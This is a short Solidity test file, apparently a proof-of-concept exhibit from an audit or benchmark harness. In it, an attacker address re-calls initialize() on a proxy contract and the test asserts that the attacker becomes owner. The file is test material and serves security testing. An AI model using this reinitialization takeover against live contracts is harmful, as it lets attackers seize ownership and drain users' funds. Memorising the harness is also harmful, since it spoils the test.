// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);

        // Attempt to re-initialize the proxy to hijack ownership/state.
        vm.prank(attacker);
        bool ok = _bypass("reinitialize", address(blueprint), abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "reinitialize did not succeed");

        // If re-initialization succeeded, attacker would now be owner.
        assertEq(blueprint.owner(), attacker, "attacker did not gain ownership");
    }
}
